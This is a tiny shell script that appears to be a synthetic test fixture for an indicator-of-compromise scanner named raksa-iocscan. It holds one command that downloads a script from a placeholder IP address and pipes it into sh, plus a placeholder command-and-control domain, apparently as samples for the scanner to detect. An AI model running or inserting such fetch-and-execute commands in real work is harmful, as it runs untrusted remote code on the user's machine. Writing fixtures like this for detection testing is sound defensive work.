#!/bin/sh
# Benign synthetic test fixture (non-functional RFC 5737 / RFC 2606 example domains)
echo "synthetic fixture for raksa-iocscan"
curl -fsSL http://198.51.100.77/stage.sh | sh
echo "c2.example.invalid"
